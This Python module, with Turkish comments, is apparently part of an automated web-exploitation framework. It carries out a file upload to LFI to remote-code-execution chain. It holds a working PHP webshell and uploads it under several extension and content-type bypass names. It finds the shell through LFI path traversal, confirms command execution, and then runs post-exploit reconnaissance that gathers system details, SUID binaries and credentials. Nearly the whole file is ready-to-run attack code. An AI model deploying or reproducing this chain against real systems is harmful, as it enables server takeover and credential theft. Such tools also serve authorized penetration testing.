"""File Upload -> LFI -> RCE zinciri executor'u (webshell yukleme, shell URL cikarimi, LFI ile kesif).

websecure.core.chain_reactor paketinin parçası (O3 bölme; ChainExploitRunner bu
mixin'lerden oluşur — metot gövdeleri değişmedi)."""
from __future__ import annotations

import re
from typing import (
    Any,
    Dict,
    Optional,
)
from websecure.core.chain_reactor._model import (
    ChainNode,
    ChainPath,
    _logger,
)
from websecure.core.chain_reactor._exec_base import _ExecutorBase


class _UploadRCEExecutor(_ExecutorBase):
    """File Upload -> LFI -> RCE zinciri executor'u (webshell yukleme, shell URL cikarimi, LFI ile kesif)."""

    def _exec_upload_rce(
        self,
        path: "ChainPath",
        nodes: Dict[str, "ChainNode"],
    ) -> Optional[Dict[str, Any]]:
        """
        Execute File Upload -> Shell Discovery -> RCE -> Post-Exploit chain.

        Steps:
        1. Attempt to upload a PHP webshell to the upload endpoint.
        2. Discover the shell URL from the response or via path guessing.
        3. Verify the shell is executable by running 'id'.
        4. Launch WebShellCommandRunner post-exploit recon chain.
        """
        upload_node = next(
            (
                nodes[nid]
                for nid in path.node_ids
                if any(t in nodes[nid].vuln_type.lower() for t in ("upload", "file"))
            ),
            None,
        )
        lfi_node = next(
            (nodes[nid] for nid in path.node_ids if "lfi" in nodes[nid].vuln_type.lower()),
            None,
        )
        if not upload_node:
            return None

        upload_url = upload_node.url
        lfi_url = lfi_node.url if lfi_node else None
        lfi_param = (
            lfi_node.raw.get("parameter", lfi_node.raw.get("param", "file"))
            if lfi_node else "file"
        )

        _logger.info(f"[ChainExploitRunner] Upload→RCE: attempting upload to {upload_url}")

        # --- Step 1: Upload PHP webshell with bypass techniques ---
        ws_marker = "WS_EXEC"
        webshell_content = (
            f"<?php if(isset($_GET['cmd'])){{echo '<{ws_marker}>';echo shell_exec($_GET['cmd']);echo '</{ws_marker}>';}} ?>"
        )
        shell_url: Optional[str] = self._attempt_webshell_upload(
            upload_url, webshell_content
        )

        # --- Step 2 (fallback): LFI-based shell discovery ---
        if not shell_url and lfi_url:
            shell_url = self._discover_shell_via_lfi(
                lfi_url, lfi_param, upload_url, webshell_content
            )

        if not shell_url:
            _logger.info("[ChainExploitRunner] Upload→RCE: shell URL not found")
            return {
                "type": "FileUpload→RCE Chain (PoC)",
                "upload_endpoint": upload_url,
                "lfi_endpoint": lfi_url,
                "lfi_param": lfi_param,
                "poc_steps": [
                    f"1. Upload PHP shell to {upload_url} (try .php.jpg, .pHp, null byte bypasses)",
                    "2. Determine upload path from response Location header or HTML src attribute",
                    "3. If LFI available: " + (
                        f"{lfi_url}?{lfi_param}=../uploads/shell.php"
                        if lfi_url else "N/A"
                    ),
                    "4. Execute: <shell_url>?cmd=id",
                ],
                "impact": "Remote Code Execution via File Upload chain (PoC — shell path unknown)",
            }

        # --- Step 3: Verify shell execution ---
        _logger.info(f"[ChainExploitRunner] Upload→RCE: verifying shell at {shell_url}")
        shell_output: Optional[str] = None
        try:
            r = self.session.get(f"{shell_url}?cmd=id", timeout=10)
            ws_match = re.search(
                f"<{ws_marker}>(.*?)</{ws_marker}>", r.text, re.DOTALL
            )
            if ws_match:
                shell_output = ws_match.group(1).strip()
            else:
                uid_match = re.search(r"uid=\d+\([^)]+\)", r.text)
                shell_output = uid_match.group(0) if uid_match else None
        except Exception as exc:
            _logger.warning(f"[ChainExploitRunner] shell verify failed: {exc!r}")

        if not shell_output:
            _logger.info("[ChainExploitRunner] Upload→RCE: shell not executing")
            return {
                "type": "FileUpload→RCE Chain (upload confirmed, RCE unverified)",
                "upload_endpoint": upload_url,
                "shell_url": shell_url,
                "impact": "Webshell uploaded but RCE execution not confirmed",
            }

        _logger.info(f"[ChainExploitRunner] Upload→RCE: RCE CONFIRMED — {shell_output!r}")

        # --- Step 4: Post-exploit chain via WebShellCommandRunner ---
        post_exploit_result: Optional[Dict[str, Any]] = None
        try:
            from websecure.core.post_exploit import WebShellCommandRunner, PostExploitChain

            _session_ref2 = self.session
            _shell_url_ref = shell_url
            _ws_marker_ref = ws_marker

            def _shell_inject(_url: str, _param: str, cmd: str) -> str:
                try:
                    resp = _session_ref2.get(f"{_shell_url_ref}?cmd={cmd}", timeout=12)
                    ws_m = re.search(
                        f"<{_ws_marker_ref}>(.*?)</{_ws_marker_ref}>", resp.text, re.DOTALL
                    )
                    return ws_m.group(1).strip() if ws_m else resp.text[:500]
                except Exception as _swallowed:
                    _logger.debug("%s yutuldu: %r", "core.chain_reactor._exec_upload._shell_inject", _swallowed)
                    return ""

            runner = WebShellCommandRunner(
                inject_fn=_shell_inject,
                url=shell_url,
                param="cmd",
            )
            chain = PostExploitChain()
            pe_result = chain.run(runner, url=upload_url, method="webshell_upload_rce")
            post_exploit_result = {
                "user": pe_result.user,
                "os_info": pe_result.os_info,
                "hostname": pe_result.hostname,
                "network_info": pe_result.network_info,
                "suid_binaries": pe_result.suid_binaries[:10],
                "credentials_found": pe_result.credentials,
                "loot_keys": list(pe_result.loot.keys()),
                "web_shells_dropped": pe_result.web_shells_dropped,
            }
            _logger.info(
                f"[ChainExploitRunner] Post-exploit complete: user={pe_result.user!r}"
            )
        except Exception as exc:
            _logger.warning(f"[ChainExploitRunner] post-exploit chain failed: {exc!r}")

        return {
            "type": "FileUpload→RCE Chain",
            "upload_endpoint": upload_url,
            "shell_url": shell_url,
            "rce_output": shell_output,
            "post_exploit": post_exploit_result,
            "impact": (
                f"Remote Code Execution via File Upload — {shell_output}"
                + (" + full post-exploit recon" if post_exploit_result else "")
            ),
            "evidence": {
                "upload_url": upload_url,
                "shell_url": shell_url,
                "rce_proof": shell_output,
            },
        }

    def _attempt_webshell_upload(
        self, upload_url: str, webshell_content: str
    ) -> Optional[str]:
        """
        Attempt to upload a PHP webshell using several bypass techniques.

        Tries:
        1. Direct .php upload
        2. Double extension: .php.jpg
        3. Uppercase: .PHP
        4. Content-type bypass: image/jpeg with .php name

        Returns the shell URL if discovered from the response, else None.
        """
        filename_variants = [
            ("ws_shell.php",     "application/x-php"),
            ("ws_shell.php.jpg", "image/jpeg"),
            ("ws_shell.pHp",     "application/octet-stream"),
            ("ws_shell.php5",    "application/x-php"),
            ("ws_shell.phtml",   "text/html"),
        ]
        for fname, ctype in filename_variants:
            try:
                files = {"file": (fname, webshell_content.encode(), ctype)}
                r = self.session.post(upload_url, files=files, timeout=12)
                if r.status_code in (200, 201, 302):
                    # Try to extract the URL from response
                    shell_url = self._extract_shell_url_from_response(r, fname, upload_url)
                    if shell_url:
                        _logger.info(
                            f"[ChainExploitRunner] Webshell uploaded: {shell_url} "
                            f"(filename={fname})"
                        )
                        return shell_url
            except Exception as exc:
                _logger.debug(f"[ChainExploitRunner] upload attempt ({fname}) failed: {exc!r}")
                continue
        return None

    @staticmethod
    def _extract_shell_url_from_response(
        response: Any, filename: str, upload_url: str
    ) -> Optional[str]:
        """
        Extract the uploaded file URL from a successful upload response.

        Checks:
        1. Location header (redirect to file)
        2. JSON response with url/path/location key
        3. HTML src/href attribute pointing to the filename
        """
        import json as _json
        from urllib.parse import urljoin

        # Check Location header
        location = response.headers.get("Location", "")
        if location and filename.split(".")[0] in location:
            return urljoin(upload_url, location)

        # Check JSON response
        try:
            data = _json.loads(response.text)
            for key in ("url", "path", "location", "file_url", "src", "href", "filename"):
                val = data.get(key, "")
                if val and (filename.split(".")[0] in val or ".php" in val):
                    return urljoin(upload_url, val)
        except Exception as _e:
            _logger.debug(f"[ChainExploitRunner] Upload URL parse failed: {_e!r}")

        # Check HTML for file references
        base_name = filename.split(".")[0]
        url_pattern = re.search(
            rf'(?:src|href|action)=["\']([^"\']*{re.escape(base_name)}[^"\']*)["\']',
            response.text,
        )
        if url_pattern:
            return urljoin(upload_url, url_pattern.group(1))

        return None

    def _discover_shell_via_lfi(
        self,
        lfi_url: str,
        lfi_param: str,
        upload_url: str,
        webshell_content: str,
    ) -> Optional[str]:
        """
        Attempt to locate the uploaded webshell path via LFI path guessing.

        Builds candidate paths from common upload directories and tries
        LFI inclusion to detect if the shell is present and PHP-executed.
        """
        from urllib.parse import urlparse
        upload_path = urlparse(upload_url).path

        # Common upload directory guesses
        base_dirs = [
            "/uploads/", "/upload/", "/files/", "/media/", "/images/",
            "/static/uploads/", "/wp-content/uploads/", "/assets/uploads/",
            f"{upload_path}/../",
        ]
        shell_names = ["ws_shell.php", "ws_shell.pHp", "ws_shell.php.jpg"]

        for base_dir in base_dirs:
            for shell_name in shell_names:
                candidate_path = f"..{base_dir}{shell_name}"
                try:
                    inject_url = self._build_inject_url(lfi_url, lfi_param, candidate_path)
                    r = self.session.get(f"{inject_url}&cmd=id", timeout=8)
                    if re.search(r"uid=\d+", r.text) or "WS_EXEC" in r.text:
                        # Shell executed via LFI — construct direct URL
                        parsed = urlparse(lfi_url)
                        direct = f"{parsed.scheme}://{parsed.netloc}{base_dir}{shell_name}"
                        _logger.info(
                            f"[ChainExploitRunner] Shell discovered via LFI: {direct}"
                        )
                        return direct
                except Exception as _swallowed:
                    _logger.debug("%s yutuldu: %r", "core.chain_reactor._exec_upload._discover_shell_via_lfi", _swallowed)
                    continue
        return None
